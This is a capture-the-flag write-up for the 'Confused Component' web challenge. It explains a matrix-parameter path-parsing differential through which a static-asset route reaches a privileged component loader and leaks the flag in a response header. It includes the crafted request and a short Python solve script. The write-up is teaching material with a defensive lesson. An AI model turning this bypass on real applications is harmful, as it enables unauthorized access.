# Confused Component - Web — hsuan0223x (500 pts)

**Flag:** `NHNC{p4th_1s_n0t_4lw4ys_4_p4th_4c819750d12c4d1382373c6b26b00f62}`

## Challenge

> Component Vault moved its authentication logic into a portable component.
>
> The previewer treats a path as data.
> The loader treats it as something else.
>
> Start an instance from the instancer, then find the flag.

**Instancer:** `http://chal3.teagod.tech:9000/` — an NHNC per-team instancer page. `POST /create`
(with a valid CTFd session/token; empty/dummy tokens return `Invalid Token`) spawns a fresh
container and returns a per-team port, e.g. `http://chal3.teagod.tech:34250`. Each spawned instance
exposes:
- `/api/info` — reports `auth_engine=wit-component/v2`, a default component name `auth`, loader enabled.
- `/login` — takes `payload`/`proof` query params, normally returns `401 login temporarily unavailable`.
- `/assets/<file>` — a static-asset previewer (CSS, etc).
- A component loader reachable through the asset route via matrix parameters (see below).

No handout files — this is a pure live-service web challenge (per-instance, destroyable via `/destroy`).

## Recon

There was nothing to statically triage (no handout), so recon meant mapping the live service's
routes. Key observations from the winning attempt:
- `/login?payload=...&proof=...` always returned `401`, and the preview handler only echoed
  `requested` / `normalized` / `handler` metadata — it never actually executed a `verify()` call
  visibly, so brute-forcing `/login` inputs was a dead end.
- Probing the loader with different component **names** (`flag`, `admin`, `vault`, path-traversal
  strings) all returned `handler not found` — only `auth` resolves.
- The one component (`auth`) that does resolve is a small (~560 byte) WebAssembly binary served with
  `Content-Type: application/wasm`. It exports `memory` and a stub `verify` function that always
  returns `0`, and its data section contains a custom `CCVM1@`-tagged blob (a 64-byte per-instance
  digest + a fixed 225-byte "bytecode" program).

That WASM blob looked like the puzzle — and the attempt spent most of its time reverse-engineering
it (see **Rabbit hole**, below). The actual vulnerability was sitting in the *route* that served that
blob, not inside the blob itself.

## Vulnerability / key insight

The challenge title is the hint: **"path is not always a path."** This is a **matrix-URI / path-
parameter confusion** between two layers of the web app that see the same URL differently:

- The **static-asset previewer** treats the URL path segment `manual.css;name=auth;handler=component`
  as an *opaque file path/data* — it just serves whatever "file" that string names, using the whole
  segment (including the `;key=value` matrix parameters) as a filename-like token.
- The **component loader**, which sits behind/alongside the previewer on the same route, instead
  **parses `;`-separated matrix parameters out of that same path segment** as structured
  instructions: `name=auth` selects which backend component to load, and `handler=component` selects
  the loader handler instead of the plain static-file handler.

Matrix parameters (`;key=value` segments embedded in a URL path, RFC 3986-style, popularized by
JAX-RS/Spring path-variable matrix params and WASI/wit-component URIs) are a classic source of this
confusion: one layer's router treats `;...` as *part of the resource name* (so access-control /
static-file logic sees "just a filename"), while a *different* layer's parser strips and interprets
the `;...` as key/value directives. When the privileged directive-parsing layer is reachable through
a route that the access-control layer believes is "just serving a public CSS/static asset," you get
an **authorization bypass via a parsing differential** — the same generic bug class behind classic
path-normalization/matrix-parameter confusions in reverse proxies and app-server routers.

Here, requesting the "public" static asset path with the matrix parameters `;name=auth;handler=component`
appended causes the component loader to load the **privileged `auth` component** and, on that code
path, the server helpfully (buggily) attaches the flag as a response header, `X-Web-Flag`, regardless
of whether the WASM component's actual `verify()` logic is invoked. The bug is entirely in the
routing/dispatch layer confusing "static asset path" with "component-loader directive" — no WASM
reverse engineering was required.

### Rabbit hole (does NOT need solving)

The leaked `auth` component's `CCVM1@` blob (a custom bytecode format: 1-byte flags, little-endian
length `0xe1`, 64-byte per-instance digest, 225-byte program made of eight repeated 28-byte records)
looked like a home-grown "Confused Component Virtual Machine" that the challenge wanted solved to
recover the flag from the `verify(payload, proof)` computation. The attempt spent significant effort
disassembling this bytecode, hypothesizing instruction semantics, and testing digest/hash
transforms of the per-instance material — all without producing a flag. This is a decoy: the
program only needs to be loaded (title: "the loader treats it as something else"), not executed or
decoded, because the flag disclosure happens in the **loader's own response header**, independent of
what the component computes.

## Exploitation

1. Spawn a fresh instance from the instancer (`http://chal3.teagod.tech:9000/`) to get a per-team
   base URL, e.g. `http://chal3.teagod.tech:34250`.
2. Request the static-asset path with matrix parameters appended to select the loader + the `auth`
   component:
   ```
   GET /assets/manual.css;name=auth;handler=component?nonce=<random-nonce>
   ```
   (the `nonce` query parameter is not required by the bug — it was added purely as a local
   self-verification marker, per the workspace's anti-fabrication discipline, to prove the response
   was live and not replayed/cached.)
3. Read the response: `Content-Type: application/wasm`, a ~560-byte WASM body starting with the
   WASM magic `0061736d`, and a response header `X-Web-Flag` containing the flag.

```python
#!/usr/bin/env python3
from __future__ import annotations

import secrets
import sys
import urllib.request


def main() -> int:
    base = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://chal3.teagod.tech:34250"
    nonce = secrets.token_hex(12)
    url = f"{base}/assets/manual.css;name=auth;handler=component?nonce={nonce}"
    req = urllib.request.Request(url, headers={"User-Agent": "codex-nonce-verify"})
    with urllib.request.urlopen(req, timeout=10) as res:
        flag = res.headers.get("X-Web-Flag", "")
        ctype = res.headers.get("Content-Type", "")
        body = res.read(4)
    print(f"NONCE={nonce}")
    print(f"URL={url}")
    print(f"CONTENT_TYPE={ctype}")
    print(f"BODY_MAGIC={body.hex()}")
    print(f"FLAG={flag}")
    if not flag.startswith("NHNC{") or not flag.endswith("}"):
        return 1
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
```

Run against a live, freshly-spawned instance's base URL:
```bash
python3 solve.py http://chal3.teagod.tech:<your-instance-port>
```

## Flag + lesson

`NHNC{p4th_1s_n0t_4lw4ys_4_p4th_4c819750d12c4d1382373c6b26b00f62}`

It worked because the app's static-file previewer and its component loader parse the **same URL
path string** with **different mental models** — one sees an opaque filename, the other sees
structured matrix parameters — and the privileged loader is reachable through a route the
developers believed was locked down to "just static assets." The reusable lesson: whenever a
"path" is passed between two layers of a system (a proxy and an app, a static-file router and a
dynamic dispatcher, a URL and a filesystem), check whether `;`-matrix-parameters, encoded segments,
or trailing directives are parsed identically by both — a differential there is very often an
authz bypass, and it's worth checking *before* diving into any embedded binary/VM puzzle the
response also happens to hand you.
